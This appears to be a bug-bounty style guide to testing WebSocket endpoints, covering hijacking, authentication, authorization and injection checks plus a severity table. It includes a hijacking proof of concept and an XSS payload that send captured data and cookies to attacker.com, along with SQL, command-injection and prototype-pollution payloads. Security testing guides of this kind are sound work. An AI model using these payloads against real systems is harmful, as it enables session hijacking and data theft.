# Hunt: WebSocket Security Testing

## Overview

WebSockets provide full-duplex communication. Common issues:
- Authentication bypass (upgrades without checking session)
- Missing origin validation (cross-site WebSocket hijacking)
- Injection flaws in messages (SQLi, XSS, command injection)
- Authorization flaws (access to other users' channels)

## Detecting WebSockets

```bash
# Look for in page source or DevTools Network tab (WS filter)
# Headers during upgrade:
GET /ws HTTP/1.1
Upgrade: websocket
Connection: Upgrade

# Or look for ws:// or wss:// in JS source
grep -r "new WebSocket\|ws://\|wss://" js/
```

## Testing with wscat

```bash
# Connect
wscat -c wss://target.com/ws -H "Cookie: session=YOUR_SESSION"

# Or with Bearer token
wscat -c wss://target.com/ws -H "Authorization: Bearer TOKEN"

# Once connected, send messages interactively
> {"action":"subscribe","channel":"user_123"}
< {"data": {...}}
```

## Cross-Site WebSocket Hijacking (CSWSH)

**Vulnerability**: Server doesn't validate `Origin` header during WebSocket upgrade.

**PoC:**
```html
<html>
<body>
<script>
  var ws = new WebSocket("wss://target.com/ws");
  ws.onopen = function() {
    ws.send('{"action":"getProfile","userId":"ALL"}');
  };
  ws.onmessage = function(e) {
    // Exfiltrate all data
    fetch("https://attacker.com/steal?data=" + encodeURIComponent(e.data));
  };
</script>
</body>
</html>
```

**Test:**
```bash
# Upgrade request with wrong origin
curl -s -i \
  -H "Connection: Upgrade" \
  -H "Upgrade: websocket" \
  -H "Host: target.com" \
  -H "Origin: https://attacker.com" \
  -H "Sec-WebSocket-Key: $(openssl rand -base64 16)" \
  -H "Sec-WebSocket-Version: 13" \
  "https://target.com/ws"
```

## Authentication Testing

```bash
# 1. No session at all
wscat -c wss://target.com/ws

# 2. Invalid session
wscat -c wss://target.com/ws -H "Cookie: session=INVALID"

# 3. Valid upgrade but no auth in messages
wscat -c wss://target.com/ws -H "Cookie: session=YOUR_SESSION"
> {"action":"adminDump"}
```

## Authorization Testing

```bash
# Connect as User A, request User B's data
wscat -c wss://target.com/ws -H "Cookie: session=USER_A_SESSION"

# Try accessing another user's channel
> {"action":"subscribe","channel":"user_B_ID"}
> {"action":"getMessages","userId":"USER_B_ID"}
> {"action":"readChat","roomId":"PRIVATE_ROOM_B"}
```

## Injection in WebSocket Messages

```bash
# SQLi
> {"message":"' OR '1'='1"}
> {"userId":"1 OR 1=1--"}

# XSS (if data reflected in another user's browser)
> {"message":"<script>alert(document.domain)</script>"}
> {"name":"<img src=x onerror=fetch('https://attacker.com/?c='+document.cookie)>"}

# Command injection
> {"action":"ping","host":"127.0.0.1; id"}

# SSTI
> {"template":"{{7*7}}"}
```

## Message Format Manipulation

```bash
# Try different message types
> {"type":"admin","action":"listUsers"}
> {"event":"internal","data":"debug"}
> {"action":"subscribe","channel":"admin"}

# Type juggling
> {"userId": null}
> {"userId": true}
> {"userId": ["user_A", "user_B"]}

# Prototype pollution via JSON
> {"__proto__":{"isAdmin":true}}
> {"constructor":{"prototype":{"isAdmin":true}}}
```

## WebSocket Fuzzing with Burp

1. Intercept WebSocket traffic in Burp (Proxy → WebSocket history)
2. Right-click a message → Send to Repeater
3. Fuzz individual fields in Repeater
4. Or use Burp's Intruder on WebSocket messages

## Token in WebSocket URL (Leakage)

```bash
# If token is in URL:
wss://target.com/ws?token=JWT_TOKEN

# → Leaks in server logs, Referer headers, browser history
# Document as information disclosure
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| CSWSH → access another user's data | High-Critical |
| No authentication on WebSocket upgrade | High |
| Authorization bypass (access other users' channels) | High |
| XSS via WebSocket message reflection | High (if stored/sent to others) |
| SQLi via WebSocket parameters | High-Critical |
| Token exposed in WebSocket URL | Medium |
| Missing TLS (ws:// instead of wss://) | Medium |
